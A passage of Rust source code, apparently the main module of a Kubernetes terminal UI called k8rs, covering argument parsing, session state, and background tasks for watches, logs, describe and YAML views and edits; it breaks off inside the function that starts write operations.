// Tests are often long tables of cases; the build without tests still checks every other function.
#![cfg_attr(test, allow(clippy::too_many_lines))]

mod app;
mod approve;
mod audit;
mod capacity;
mod cert_report;
mod certs;
mod changes;
mod cronjob;
mod delete;
mod describe;
mod drain;
mod edit;
mod evict;
mod follow;
mod forward;
mod k8s;
mod kubeconfigs;
mod login;
mod marks;
mod ops;
mod owner;
mod restart;
mod rules;
mod scale;
mod shell;
mod theme;
mod tty;
mod ui;
mod undo;
mod versions;
mod waste;
mod yaml;

use std::backtrace::{Backtrace, BacktraceStatus};
use std::cell::{Cell, RefCell};
use std::collections::{BTreeMap, HashMap};
use std::ffi::{OsStr, OsString};
use std::fmt::Debug;
use std::hash::Hash;
use std::io::Write;
use std::panic::PanicHookInfo;
use std::path::{Path, PathBuf};
use std::process::ExitCode;
use std::sync::atomic::{AtomicBool, AtomicU8, AtomicU64, Ordering};
use std::sync::mpsc::RecvTimeoutError;
use std::sync::{Arc, Mutex, MutexGuard, PoisonError, Weak, mpsc};
use std::thread;
use std::time::{Duration, Instant};

use crossterm::clipboard::CopyToClipboard;
use futures::future::{AbortHandle, abortable};
use k8s_openapi::api::apps::v1::{DaemonSet, Deployment, StatefulSet};
use k8s_openapi::api::autoscaling::v2::HorizontalPodAutoscaler;
use k8s_openapi::api::batch::v1::{CronJob, Job};
use k8s_openapi::api::core::v1::{
    ConfigMap, Event as CoreEvent, Node, PersistentVolume, PersistentVolumeClaim, Pod, Service,
};
use k8s_openapi::api::networking::v1::{Ingress, IngressClass, NetworkPolicy};
use k8s_openapi::api::storage::v1::StorageClass;
use k8s_openapi::jiff::Timestamp;
use k8s_openapi::serde::de::DeserializeOwned;
use kube::core::{DynamicObject, NamespaceResourceScope};
use kube::runtime::watcher;
use kube::{Api, Client};
use signal_hook::consts::{SIGINT, SIGQUIT, SIGWINCH};
use signal_hook::flag::register_conditional_default;
use signal_hook::low_level::raise;
use tokio::runtime::Runtime;
use tokio::sync::{mpsc as async_mpsc, oneshot, watch};
use tokio::task::{JoinHandle, JoinSet};

use ratatui::backend::{Backend, CrosstermBackend};
use ratatui::crossterm::cursor::Show;
use ratatui::crossterm::event::{
    self, DisableBracketedPaste, EnableBracketedPaste, Event, KeyCode, KeyEvent, KeyModifiers,
};
use ratatui::crossterm::execute;
use ratatui::crossterm::terminal::{EnterAlternateScreen, disable_raw_mode, enable_raw_mode};
use ratatui::{DefaultTerminal, Terminal};
use tokio::signal::unix::{SignalKind, signal};

use crate::app::{
    App, DescribeEvent, DescribeRequest, Follow, KindRequest, LogEvent, LogRequest, Object,
    OpAnswer, OpRequest, OwnerRequest, RETRY_SECONDS, ReportRequest, ScaleRequest, Step, Subject,
    YamlRequest, apply_creates, apply_current_pods, apply_describe, apply_events, apply_file_added,
    apply_files_change, apply_followed, apply_hpas, apply_jobs, apply_kind, apply_load_failure,
    apply_loaded, apply_log, apply_looked, apply_mark_change, apply_marks, apply_namespaces,
    apply_nodes, apply_op, apply_owner, apply_pods, apply_reports, apply_standing, apply_version,
    apply_yaml, cancel_confirm, connect_ops, copy_told, fit_question, forward_failed, forward_over,
    handle_key, handle_paste, open_contexts, ops_for, place_name, refresh_follow, refresh_forwards,
    refresh_owner, refresh_problems, refresh_reports, renew_view, reset_for_context, resume_view,
    retry_kind, retry_version, saw_confirm, saw_question, saw_status, say, shell_over, wake_in,
    wants_retry, wants_version_retry, write_ops, writes_off,
};
use crate::app::{
    EditRequest, EditStart, FileRequest, Listed, MarkRequest, OwnContexts, edit_over, edit_refused,
    give_back, is_token_refused, lose_login, take_again, takes_draft,
};
use crate::describe::{mask_env, trim_meta, whole};
use crate::edit::{Draft, Ended, edit_file, edited};
use crate::evict::Halt;
use crate::follow::{Rollout, goal_of, rollout};
use crate::forward::{End as ForwardEnd, Forward};
use crate::k8s::{API_TIMEOUT, Mark, bounded, bounded_message, message_text};
use crate::k8s::{
    AddedContexts, Clashes, Cluster, ClusterRoleBindingRow, ClusterRoleRow, ConfigMapKeys,
    ConfigMapRow, ContextId, CronJobRow, DaemonSetRow, DeploymentRow, EventListRow, Failure,
    GatewayKind, HpaRow, IngressClassRow, IngressRow, JobRow, KindId, KindRow, KindUpdate, Loaded,
    LogBuffer, LogSpec, Logins, NetworkPolicyRow, PvRow, PvcRow, ReportUpdate, RoleBindingRow,
    RoleRow, ServiceAccountRow, ServiceRow, SetupError, Signal, StatefulSetRow, StorageClassRow,
    TableRow, certificate_api, connect, gateway_api, gateway_row, list_all, list_contexts, load,
    look_found, look_into, reconnect, row_of, scoped_api, slim, slim_certificate,
    slim_create_event, slim_csr, slim_event, slim_event_saying_cut, slim_hpa, slim_ingress,
    slim_job, slim_node, slim_pdb, slim_policy, slim_pvc, slim_service, start_context, stream_logs,
    watch_kind, watch_with_relist,
};
use crate::k8s::{read_namespaces_again, read_version_again, strip_control};
use crate::kubeconfigs::AddedFiles;
use crate::login::{Gate, InVain};
use crate::marks::{Marks, MarksFile};
use crate::ops::{Checked, Edited, Op, Ops, Target};
use crate::owner::{Owner, Standing, owned_replica_sets, read_owner, read_standing};
use crate::rules::{CREATE_EVENTS, POD_EVENTS};
use crate::shell::{End, Over, Shell};
use crate::theme::{Flavour, read_saved, saved_theme_path, theme, truecolor, write_saved};
use crate::yaml::{Shown, YamlDoc, yaml_doc};

const USAGE: &str = "\
k8rs - a Kubernetes terminal UI

Usage: k8rs [OPTIONS]

Options:
      --context <NAME>  kubeconfig context to use (default: current-context)
      --read-only       never change the cluster, whatever is pressed
      --theme <NAME>    latte, frappe, macchiato or mocha; remembered for next time
                        (default: mocha)
  -h, --help            Print help
  -V, --version         Print version

Environment:
  KUBE_EDITOR, EDITOR   the editor of the edit key (m), such as \"code -w\" (default: vi).
                        It is split at spaces; quotes are not understood.
                        The file it opens shows hidden values, such as passwords.";

#[derive(Debug, PartialEq)]
struct Options {
    flavour: Option<Flavour>,
    context: Option<String>,
    read_only: bool,
}

#[derive(Debug, PartialEq)]
enum Command {
    Run(Options),
    Help,
    Version,
    Invalid(String),
}

fn parse(args: &[String]) -> Command {
    let mut options = Options {
        flavour: None,
        context: None,
        read_only: false,
    };
    let mut args = args.iter().map(String::as_str).peekable();
    while let Some(arg) = args.next() {
        match (arg, args.next_if(|value| !value.starts_with('-'))) {
            ("-h" | "--help", _) => return Command::Help,
            ("-V" | "--version", _) => return Command::Version,
            ("--theme", Some(name)) => match name.parse() {
                Ok(flavour) => options.flavour = Some(flavour),
                Err(()) => return Command::Invalid(format!("unknown theme '{name}'")),
            },
            ("--context", Some(name)) => options.context = Some(name.to_owned()),
            ("--read-only", None) => options.read_only = true,
            ("--read-only", Some(stray)) => {
                return Command::Invalid(format!("unknown argument '{stray}'"));
            }
            ("--theme" | "--context", None) => {
                return Command::Invalid(format!("{arg} needs a name"));
            }
            _ => return Command::Invalid(format!("unknown argument '{arg}'")),
        }
    }
    Command::Run(options)
}

const RETRY_EVERY: Duration = Duration::from_secs(RETRY_SECONDS);
// Objects per LIST page. A page is decoded whole, at several times its size, before its rows
// drop the rest; one object holds up to 256 KiB of annotations, or 1 MiB of ConfigMap values.
// Each page is a round trip, so smaller is slower on a far cluster.
const ROW_PAGE: u32 = 50;
const CONFIG_MAP_PAGE: u32 = 20;
// Updates a watcher may queue before the event loop catches up.
const WATCH_BUFFER: usize = 64;
const CHANGE_UNSAVED: &str =
    "the last change to the protected contexts or the added files may not be saved";
// How long leaving waits for a mark, or the list of added files, that is still being written.
const MARKS_EXIT_LIMIT: Duration = Duration::from_secs(2);
// The same for the audit line of a cancel, and for the answer to a write that was sent.
const OP_EXIT_LIMIT: Duration = Duration::from_secs(2);

// The same for threads that are still busy, as one that waits for a login program.
const RUNTIME_EXIT_LIMIT: Duration = Duration::from_millis(200);

const MODE_LOST: &str = "The settings of the terminal could not be put back.";
const HALF_KEY: &str = "The editor did not open: a key was half read. Press m again.";
const NO_SHELL_LINE: &str = "the audit log may have no line for the end of a shell";
const NO_FORWARD_LINE: &str = "the audit log may have no line for the end of a forward";

// The outcome behind it needs the rest of the row.
const LATE_CONTEXT_MAX: usize = 24;

const READER_STOP_TRIES: u32 = 10;
const READER_STOP_WAIT: Duration = Duration::from_millis(50);

enum Msg {
    Terminal(Event),
    // The first field is the session's epoch: an answer from a context that was left is dropped.
    Nodes(u64, Box<KindUpdate<Node>>),
    Pods(u64, Box<KindUpdate<Pod>>),
    Events(u64, Box<KindUpdate<CoreEvent>>),
    Creates(u64, Box<KindUpdate<CoreEvent>>),
    Jobs(u64, Box<KindUpdate<Job>>),
    Hpas(u64, Box<KindUpdate<HorizontalPodAutoscaler>>),
    Loaded(u64, Box<Result<Loaded, Failure>>),
    Connected(u64, Box<Result<Cluster, SetupError>>),
    // The new context has a login program, which is running.
    LoginWait(u64),
    // The program may run again.
    LoginOpened(u64),
    // It cannot be let run again on this connection.
    LoginGone(u64),
    LogSignal(u64, Signal),
    // One container of a read of all, after its last lines.
    LogOver(u64, usize, Box<Result<(), Failure>>),
    // Once, when all reads are over. The last tells that the server refused, not that the
    // connection broke.
    LogEnd(u64, Box<Result<(), Failure>>, bool),
    Describe(u64, DescribeEvent),
    Yaml(u64, Box<KindUpdate<YamlDoc>>),
    Owner(u64, Result<Owner, String>),
    Standing(u64, Result<Standing, String>),
    CurrentPods(u64, Result<i32, String>),
    Follow(u64, Box<KindUpdate<Rollout>>),
    Op(u64, Box<OpAnswer>),
    // `Session.shells` has one more that waits for the terminal.
    Shell,
    // The object of an edit is in its file, or the sentence why not.
    Draft(u64, Result<(EditStart, Draft), String>),
    // How it ended, with the epoch it started in; nothing when k8rs has to go.
    Edited(u64, Box<(EditStart, Option<Ended>)>),
    // How it ended, with its sentence.
    // With whether there is something to say about it on leaving (`shell_line`).
    ShellOver(u64, Mark, String, bool),
    // The same of a port-forward, by its dialog's id.
    ForwardOver(u64, Mark, String),
    // Why one of its connections failed.
    ForwardFailed(u64, String),
    Kind(u64, Box<KindUpdate<TableRow>>),
    KindRetry(u64),
    Report(u64, ReportUpdate),
    Retry(u64),
    // `None` when the read failed.
    Version(u64, Option<String>),
    VersionRetry(u64),
    // Read with the version, and only sent when the read succeeded.
    Namespaces(u64, Vec<String>),
    Stop,
    // What the marks file holds now.
    Marks(Marks),
    // The same after a change, and why it was not written.
    MarkChanged(Marks, Option<String>),
    FilesChanged(Marks, Option<String>),
    // What logs in with the file, or why it cannot be added.
    FileLooked(u64, PathBuf, Result<Logins, String>),
    // As `FilesChanged`, but for a file that goes on the list.
    FileAdded(PathBuf, Marks, Option<String>),
    Contexts(OwnContexts, Listed),
}

struct Session {
    // The context being connected to or connected: what a retry connects to.
    // `App.context` is the cleaned copy for the screen and cannot be matched by `connect`.
    target: RefCell<ContextId>,
    // Read again for every connection: a file that is not on it runs no login program.
    added: AddedFiles,
    runtime: Runtime,
    cluster: RefCell<Arc<Cluster>>,
    // Grows with every context switch; see `Msg`.
    epoch: Cell<u64>,
    // The last dialog's id when a context was left: a shell or a forward up to it was asked for
    // before.
    left_dialog: Arc<AtomicU64>,
    // False between a switch and its connection, so a retry connects again instead of loading.
    connected: Cell<bool>,
    tx: mpsc::Sender<Msg>,
    watch_tasks: RefCell<Vec<JoinHandle<()>>>,
    // Aborted when the context is left: that ends its login program too.
    connect_task: RefCell<Option<JoinHandle<()>>>,
    // Of every connection until k8rs ends: a drain ends its last pod after its context was left.
    logins: RefCell<Vec<Arc<login::Gate>>>,
    // Asks the open watches for a new LIST; each ignores it unless it could not read an object.
    relist: watch::Sender<()>,
    marks: mpsc::Sender<MarkJob>,
    // Changes sent to the marks worker and not answered yet; leaving waits for them.
    marks_pending: Cell<usize>,
    // The latest read of the contexts; an older one that ends later is dropped.
    contexts_read: Arc<AtomicU64>,
    log_task: RefCell<Option<LogTask>>,
    describe_task: RefCell<Option<DescribeTask>>,
    yaml_task: RefCell<Option<(u64, JoinHandle<()>)>>,
    kind_task: RefCell<Option<(u64, JoinHandle<()>)>>,
    // Of the kinds of Resources, whose watch ends at each failure until the timer starts another.
    kind_in_vain: InVainOf,
    report_task: RefCell<Option<(u64, [JoinHandle<()>; 6])>>,
    version_task: RefCell<Option<JoinHandle<()>>>,
    follow_task: RefCell<Option<(u64, JoinHandle<()>)>>,
    // The steps of writes, oldest first, each until its answer is drawn. A context switch leaves
    // them alone: their audit lines have to be written.
    op_tasks: RefCell<Vec<OpTask>>,
    // The writes that leaving did not wait for any longer.
    unanswered: RefCell<Vec<Unanswered>>,
    // Connected and waiting for the terminal, oldest first, by the dialog's id. Not in the message:
    // leaving k8rs still has to end them.
    shells: Arc<WaitingShells>,
    // The edit that waits for the terminal, with its id.
    draft: RefCell<Option<(u64, EditStart, Draft)>>,
    // False while an editor has the terminal: what Ctrl+C sends is then for the editor only.
    alone: Arc<AtomicBool>,
    // The port-forwards that are open, each until its end was read; a context switch ends them.
    forwards: Arc<ForwardTasks>,
    // The epoch in which `r` asked for a login whose watches have not begun yet.
    login_opening: Cell<Option<u64>>,
}

struct ForwardTask {
    id: u64,
    context: ContextId,
    stop: watch::Sender<Option<ForwardEnd>>,
    // Gives what to say on leaving: only that the audit log took no line.
    handle: JoinHandle<Option<String>>,
}

type InVainOf = Arc<Mutex<InVain>>;

type ForwardTasks = Mutex<Vec<ForwardTask>>;

// The handle gives what to say when k8rs is left before the answer was seen.
struct OpTask {
    id: u64,
    step: Step,
    // With the context it is for.
    asked: (Op, ContextId),
    handle: JoinHandle<Option<String>>,
    // Closes when this step is over; the next one waits for it.
    over: Option<oneshot::Receiver<()>>,
    // Ends this step but not its wait for the one before it, whose audit line would be lost.
    cut: AbortHandle,
    // Ends a drain before its next pod.
    halt: Option<watch::Sender<Halt>>,
    // A shell that is open or ends: leaving waits only for the line of its end.
    ends: bool,
    // Once it was read, with what to say of it without its dialog.
    answered: Option<Late>,
}

type Late = Option<(Mark, String)>;

struct Unanswered {
    handle: JoinHandle<Option<String>>,
    // See `place_of`.
    place: String,
    // Of a shell what to say when it is cut: it may still connect, and is ended then.
    says: Option<String>,
}

// The watches of the open describe view; aborting them ends the forwarders too.
struct DescribeTask {
    id: u64,
    handles: Vec<JoinHandle<()>>,
}

// The one running log read: aborting it drops the connection.
struct LogTask {
    id: u64,
    handle: JoinHandle<()>,
    sink: Arc<Mutex<LogBuffer>>,
}

impl Session {
    fn cluster(&self) -> Arc<Cluster> {
        self.cluster.borrow().clone()
    }
}

// The load runs off the event loop, so a dead API server shows its screen at once.
fn begin_load(session: &Session) {
    let (cluster, tx) = (session.cluster(), session.tx.clone());
    let epoch = session.epoch.get();
    session.runtime.spawn(async move {
        let again = cluster.clone();
        let opened = tokio::task::spawn_blocking(move || open_login(&again)).await;
        if let Ok(false) = opened {
            let _ = tx.send(Msg::LoginGone(epoch));
            return;
        }
        let result = load(&cluster)
            .await
            .map_err(|err| Failure::from_error(&err));
        // A closed channel means the UI has already exited.
        let _ = tx.send(Msg::Loaded(epoch, Box::new(result)));
    });
}

// A newer read replaces a running one, so an older answer never lands on top of it.
fn begin_version(session: &Session) {
    stop_version(session);
    let (cluster, tx) = (session.cluster(), session.tx.clone());
    let epoch = session.epoch.get();
    let handle = session.runtime.spawn(async move {
        // Each is sent when it is there; a closed channel means the UI has already exited.
        let version = async {
            let version = read_version_again(&cluster.client, API_TIMEOUT).await;
            let _ = tx.send(Msg::Version(epoch, version));
        };
        let namespaces = async {
            if let Some(names) = read_namespaces_again(&cluster.client, API_TIMEOUT).await {
                let _ = tx.send(Msg::Namespaces(epoch, names));
            }
        };
        tokio::join!(version, namespaces);
    });
    *session.version_task.borrow_mut() = Some(handle);
}

fn on_version(app: &mut App, session: &Session, version: Option<String>) {
    if let Some(version) = version {
        apply_version(app, version);
    }
    if wants_version_retry(app) {
        let retry = Msg::VersionRetry(session.epoch.get());
        retry_later(session.tx.clone(), retry);
    }
}

fn stop_version(session: &Session) {
    if let Some(handle) = session.version_task.borrow_mut().take() {
        handle.abort();
    }
}

fn begin_log(session: &Session, request: LogRequest) {
    stop_log(session);
    let LogRequest { id, spec, others } = request;
    let cluster = session.cluster();
    let sink = Arc::new(Mutex::new(LogBuffer::default()));
    let (task_sink, tx) = (sink.clone(), session.tx.clone());
    let handle = session.runtime.spawn(async move {
        let (mut reads, mut sources) = (JoinSet::new(), HashMap::new());
        let specs: Vec<LogSpec> = std::iter::once(spec).chain(others).collect();
        for spec in specs.clone() {
            let client = if spec.follow {
                cluster.watch_client.clone()
            } else {
                cluster.client.clone()
            };
            let (sink, tx, source) = (task_sink.clone(), tx.clone(), spec.source);
            let read = reads.spawn(async move {
                let notify = |signal| {
                    // A closed channel means the UI has already exited.
                    let _ = tx.send(Msg::LogSignal(id, signal));
                };
                stream_logs(&client, &spec, &sink, notify).await
            });
            sources.insert(read.id(), source);
        }
        let mut failures = BTreeMap::new();
        while let Some(done) = reads.join_next_with_id().await {
            let (read, result) = done.unwrap_or_else(|err| (err.id(), Err(err.into())));
            let source = sources[&read];
            let refused = result.as_ref().is_err_and(Failure::is_refusal);
            let has_program = cluster.login.is_some();
            let result = result.map_err(|err| {
                let failure = Failure::from_error(&err);
                let of_user = has_program && !failure.is_of_the_node();
                failure.of_login(of_user)
            });
            if let Err(failure) = &result {
                failures.insert(source, (failure.clone(), refused));
            }
            let _ = tx.send(Msg::LogOver(id, source, Box::new(result)));
        }
        let (result, refused) = match whole_failure(&specs, failures) {
            Some((failure, refused)) => (Err(failure), refused),
            None => (Ok(()), false),
        };
        let _ = tx.send(Msg::LogEnd(id, Box::new(result), refused));
    });
    *session.log_task.borrow_mut() = Some(LogTask { id, handle, sink });
}

// The first failure in the order of the pod, when no read went well. One of a container that had
// finished does not count beside those that are followed: it is not why they ended.
fn whole_failure(
    specs: &[LogSpec],
    mut failures: BTreeMap<usize, (Failure, bool)>,
) -> Option<(Failure, bool)> {
    let follows = specs.iter().any(|s| s.follow);
    let counted = specs.iter().filter(|s| s.follow == follows);
    let failed: Option<Vec<_>> = counted.map(|s| failures.remove(&s.source)).collect();
    failed?.into_iter().next()
}

fn stop_log(session: &Session) {
    if let Some(task) = session.log_task.borrow_mut().take() {
        task.handle.abort();
    }
}

// The read goes on only for the log view that asked for it.
fn sync_log(app: &App, session: &Session) {
    let wanted = app.log.as_ref().map(|v| v.id);
    sync_task(&session.log_task, wanted, |t| t.id, || stop_log(session));
}

// A background task lives only while the view that asked for it is the open one.
fn sync_task<T>(
    slot: &RefCell<Option<T>>,
    wanted: Option<u64>,
    id: fn(&T) -> u64,
    stop: impl FnOnce(),
) {
    if slot.borrow().as_ref().map(id) != wanted {
        stop();
    }
}

fn drain_log(session: &Session, id: u64) -> LogBuffer {
    let task = session.log_task.borrow();
    task.as_ref()
        .filter(|t| t.id == id)
        .map_or_else(LogBuffer::default, |t| {
            std::mem::take(&mut *t.sink.lock().unwrap_or_else(PoisonError::into_inner))
        })
}

// The object, its events and a pod's NetworkPolicies are watched only while the describe view is open.
fn begin_describe(session: &Session, request: DescribeRequest) {
    stop_describe(session);
    let DescribeRequest { id, subject, uid } = request;
    let runtime = &session.runtime;
    let _guard = runtime.enter();
    let client = session.cluster().watch_client.clone();
    let (object_tx, object_rx) = async_mpsc::channel(WATCH_BUFFER);
    let (event_tx, event_rx) = async_mpsc::channel(WATCH_BUFFER);
    let by_name = watcher::Config::default().fields(&format!("metadata.name={}", subject.name()));
    let object = match &subject {
        Subject::Pod { namespace, .. } => {
            let api = Api::<Pod>::namespaced(client.clone(), namespace);
            watch_kind(api, by_name, whole_pod, object_tx)
        }
        Subject::Node { .. } => {
            let api = Api::<Node>::all(client.clone());
            watch_kind(api, by_name, whole_node, object_tx)
        }
        Subject::Kind {
            kind, namespace, ..
        } => watch_object(&client, *kind, namespace.as_deref(), by_name, object_tx),
    };
    let api = Api::<CoreEvent>::namespaced(client, subject.event_namespace());
    let selector = watcher::Config::default().fields(&subject.event_selector(&uid));
    let events = watch_kind(api, selector, slim_event_saying_cut, event_tx);
    forward(session, object_rx, move |u| {
        Msg::Describe(id, DescribeEvent::Object(Box::new(u)))
    });
    forward(session, event_rx, move |u| {
        Msg::Describe(id, DescribeEvent::Events(Box::new(u)))
    });
    let mut handles = vec![object, events];
    if let Subject::Pod { namespace, .. } = &subject {
        handles.push(watch_policies(session, id, namespace));
    }
    *session.describe_task.borrow_mut() = Some(DescribeTask { id, handles });
}

// The NetworkPolicies that can select the described pod. Call it inside the runtime.
fn watch_policies(session: &Session, id: u64, namespace: &str) -> JoinHandle<()> {
    let client = session.cluster().watch_client.clone();
    let (tx, rx) = async_mpsc::channel(WATCH_BUFFER);
    forward(session, rx, move |u| {
        Msg::Describe(id, DescribeEvent::Policies(Box::new(u)))
    });
    let config = watcher::Config::default().page_size(ROW_PAGE);
    watch_kind(Api::namespaced(client, namespace), config, slim_policy, tx)
}

// Env values are blanked before the object is kept at all (security.md).
fn whole_pod(pod: &Pod) -> Object {
    let mut pod = pod.clone();
    pod.spec.iter_mut().for_each(mask_env);
    trim_meta(&mut pod.metadata);
    Object::Pod(Box::new(pod))
}

// A kind without the view (`has_describe`, `has_yaml`) opens none, so no task is asked for.
fn no_watch() -> JoinHandle<()> {
    tokio::spawn(std::future::ready(()))
}

// A namespaced object as the describe view keeps it (`whole`).
fn watch_whole<K>(
    client: &kube::Client,
    namespace: Option<&str>,
    config: watcher::Config,
    wrap: fn(Box<K>) -> Object,
    tx: async_mpsc::Sender<KindUpdate<Object>>,
) -> JoinHandle<()>
where
    K: Shown + kube::Resource<Scope = NamespaceResourceScope> + DeserializeOwned,
    K: Debug + Send + 'static,
    K::DynamicType: Default + Eq + Hash + Clone,
{
    let api = scoped_api::<K>(client, namespace);
    watch_kind(api, config, move |o| wrap(Box::new(whole(o))), tx)
}

// Header values are blanked before the object is kept (security.md).
fn watch_gateway(
    client: &kube::Client,
    kind: GatewayKind,
    namespace: Option<&str>,
    config: watcher::Config,
    tx: async_mpsc::Sender<KindUpdate<Object>>,
) -> JoinHandle<()> {
    let keep = move |obj: &DynamicObject| {
        let mut obj = whole(obj);
        obj.mask_values();
        Object::GatewayApi(kind, Box::new(obj))
    };
    watch_kind(gateway_api(client, kind, namespace), config, keep, tx)
}

fn watch_object(
    client: &kube::Client,
    kind: KindId,
    namespace: Option<&str>,
    config: watcher::Config,
    tx: async_mpsc::Sender<KindUpdate<Object>>,
) -> JoinHandle<()> {
    match kind {
        KindId::Deployment => watch_whole(client, namespace, config, Object::Deployment, tx),
        KindId::StatefulSet => watch_whole(client, namespace, config, Object::StatefulSet, tx),
        KindId::DaemonSet => watch_whole(client, namespace, config, Object::DaemonSet, tx),
        KindId::Job => watch_whole(client, namespace, config, Object::Job, tx),
        KindId::CronJob => watch_whole(client, namespace, config, Object::CronJob, tx),
        KindId::Hpa => watch_whole(client, namespace, config, Object::Hpa, tx),
        KindId::Service => watch_whole(client, namespace, config, Object::Service, tx),
        KindId::Ingress => watch_whole(client, namespace, config, Object::Ingress, tx),
        KindId::NetworkPolicy => watch_whole(client, namespace, config, Object::NetworkPolicy, tx),
        KindId::GatewayClass => watch_gateway(client, GatewayKind::Class, namespace, config, tx),
        KindId::Gateway => watch_gateway(client, GatewayKind::Gateway, namespace, config, tx),
        KindId::HttpRoute => watch_gateway(client, GatewayKind::Route, namespace, config, tx),
        KindId::Pvc => watch_whole(client, namespace, config, Object::Pvc, tx),
        KindId::ConfigMap => {
            let keys = |cm: &ConfigMap| Object::ConfigMap(Box::new(ConfigMapKeys::of(cm)));
            watch_kind(scoped_api::<ConfigMap>(client, namespace), config, keys, tx)
        }
        KindId::IngressClass
        | KindId::Pv
        | KindId::StorageClass
        | KindId::ServiceAccount
        | KindId::Role
        | KindId::RoleBinding
        | KindId::ClusterRole
        | KindId::ClusterRoleBinding
        | KindId::Event => no_watch(),
    }
}

fn whole_node(node: &Node) -> Object {
    let mut node = node.clone();
    trim_meta(&mut node.metadata);
    Object::Node(Box::new(node))
}

// The one object watch of the open YAML view; the mapper decides whether values are kept.
fn begin_yaml(session: &Session, request: YamlRequest) {
    stop_yaml(session);
    let YamlRequest {
        id,
        subject,
        reveal,
    } = request;
    let runtime = &session.runtime;
    let _guard = runtime.enter();
    let client = session.cluster().watch_client.clone();
    let (tx, rx) = async_mpsc::channel(WATCH_BUFFER);
    let config = watcher::Config::default().fields(&format!("metadata.name={}", subject.name()));
    let watch = YamlWatch { config, reveal, tx };
    let handle = match &subject {
        Subject::Pod { namespace, .. } => {
            watch_yaml(Api::<Pod>::namespaced(client, namespace), watch)
        }
        Subject::Node { .. } => watch_yaml(Api::<Node>::all(client), watch),
        Subject::Kind {
            kind, namespace, ..
        } => watch_kind_yaml(&client, *kind, namespace.as_deref(), watch),
    };
    forward(session, rx, move |u| Msg::Yaml(id, Box::new(u)));
    *session.yaml_task.borrow_mut() = Some((id, handle));
}

struct YamlWatch {
    config: watcher::Config,
    reveal: bool,
    tx: async_mpsc::Sender<KindUpdate<YamlDoc>>,
}

// The mapper is a const generic, so the choice of reveal is made here once per kind.
fn watch_yaml<K>(api: Api<K>, watch: YamlWatch) -> JoinHandle<()>
where
    K: Shown + DeserializeOwned + Debug + Send + 'static,
{
    let YamlWatch { config, reveal, tx } = watch;
    if reveal {
        watch_kind(api, config, yaml_doc::<K, true>, tx)
    } else {
        watch_kind(api, config, yaml_doc::<K, false>, tx)
    }
}

fn watch_kind_yaml(
    client: &kube::Client,
    kind: KindId,
    namespace: Option<&str>,
    watch: YamlWatch,
) -> JoinHandle<()> {
    match kind {
        KindId::Deployment => watch_yaml(scoped_api::<Deployment>(client, namespace), watch),
        KindId::StatefulSet => watch_yaml(scoped_api::<StatefulSet>(client, namespace), watch),
        KindId::DaemonSet => watch_yaml(scoped_api::<DaemonSet>(client, namespace), watch),
        KindId::Job => watch_yaml(scoped_api::<Job>(client, namespace), watch),
        KindId::CronJob => watch_yaml(scoped_api::<CronJob>(client, namespace), watch),
        KindId::Hpa => watch_yaml(
            scoped_api::<HorizontalPodAutoscaler>(client, namespace),
            watch,
        ),
        KindId::Service => watch_yaml(scoped_api::<Service>(client, namespace), watch),
        KindId::Ingress => watch_yaml(scoped_api::<Ingress>(client, namespace), watch),
        KindId::IngressClass => watch_yaml(Api::<IngressClass>::all(client.clone()), watch),
        KindId::NetworkPolicy => watch_yaml(scoped_api::<NetworkPolicy>(client, namespace), watch),
        KindId::GatewayClass => {
            watch_yaml(gateway_api(client, GatewayKind::Class, namespace), watch)
        }
        KindId::Gateway => watch_yaml(gateway_api(client, GatewayKind::Gateway, namespace), watch),
        KindId::HttpRoute => watch_yaml(gateway_api(client, GatewayKind::Route, namespace), watch),
        KindId::Pvc => watch_yaml(
            scoped_api::<PersistentVolumeClaim>(client, namespace),
            watch,
        ),
        KindId::Pv => watch_yaml(Api::<PersistentVolume>::all(client.clone()), watch),
        KindId::StorageClass => watch_yaml(Api::<StorageClass>::all(client.clone()), watch),
        KindId::ConfigMap => watch_yaml(scoped_api::<ConfigMap>(client, namespace), watch),
        KindId::ServiceAccount
        | KindId::Role
        | KindId::RoleBinding
        | KindId::ClusterRole
        | KindId::ClusterRoleBinding
        | KindId::Event => no_watch(),
    }
}

// One read with a short limit, so nothing stops it: an answer for a popup that was left is dropped.
fn begin_owner(session: &Session, request: OwnerRequest) {
    let (cluster, tx) = (session.cluster(), session.tx.clone());
    session.runtime.spawn(async move {
        let (client, rs) = (&cluster.client, &request.replica_set);
        // Apart, because only `u` waits for the longer one. A closed channel means the UI has exited.
        let owner = async {
            let owner = read_owner(client, rs).await;
            let _ = tx.send(Msg::Owner(request.id, owner));
        };
        let standing = async {
            if request.wants_standing {
                let standing = read_standing(client, rs).await;
                let _ = tx.send(Msg::Standing(request.id, standing));
            }
        };
        tokio::join!(owner, standing);
    });
}

// As `begin_owner`: a late answer is dropped by its id.
fn begin_current_pods(app: &App, session: &Session, request: ScaleRequest) {
    let Some(ops) = write_ops(app) else {
        return;
    };
    let (cluster, tx) = (session.cluster(), session.tx.clone());
    session.runtime.spawn(async move {
        open_for_key(cluster).await;
        let now = ops.current_pods(&request.target).await;
        // A closed channel means the UI has already exited.
        let _ = tx.send(Msg::CurrentPods(request.id, now));
    });
}

// As `begin_owner`. A draft nobody takes removes its file.
fn begin_edit(app: &App, session: &Session, request: EditRequest) {
    let Some(ops) = write_ops(app) else {
        return;
    };
    let (cluster, tx) = (session.cluster(), session.tx.clone());
    session.runtime.spawn(async move {
        open_for_key(cluster).await;
        let draft = write_draft(&ops, &request.target).await;
        // A closed channel means the UI has already exited.
        let _ = tx.send(Msg::Draft(request.id, draft));
    });
}

async fn write_draft(ops: &Ops, target: &Target) -> Result<(EditStart, Draft), String> {
    let (object, name) = (ops.current_object(target).await?, target.label());
    let failed = |err: anyhow::Error| format!("{name}: {err:#}");
    let from = k8s_openapi::serde_json::to_value(&object).map_err(|err| failed(err.into()))?;
    let made = tokio::task::spawn_blocking(move || edit_file(&object)).await;
    let made = made.unwrap_or_else(|_| Err(anyhow::anyhow!(edit::CRASHED)));
    let draft = made.map_err(failed)?;
    let target = target.clone();
    let from = Edited(Arc::new(from));
    let start = EditStart { target, from };
    Ok((start, draft))
}

// It waits for the end of the batch, because a key in it still stops the edit.
fn on_draft(app: &mut App, session: &Session, id: u64, draft: Result<(EditStart, Draft), String>) {
    match draft {
        Ok((start, draft)) if app.edit_wait == Some(id) => {
            *session.draft.borrow_mut() = Some((id, start, draft));
        }
        Err(why) if takes_draft(app, id) => edit_refused(app, &why),
        _ => {}
    }
}

// --- START FEATURE: write-task ---
// One step of a write at a time, off the event loop. Only a dry-run is ever cut short, by the
// cancel that follows it; what was sent runs to its end and to its audit line.
fn begin_op(app: &App, session: &Session, request: OpRequest) {
    let OpRequest { id, op, step } = request;
    if step == Step::Stop {
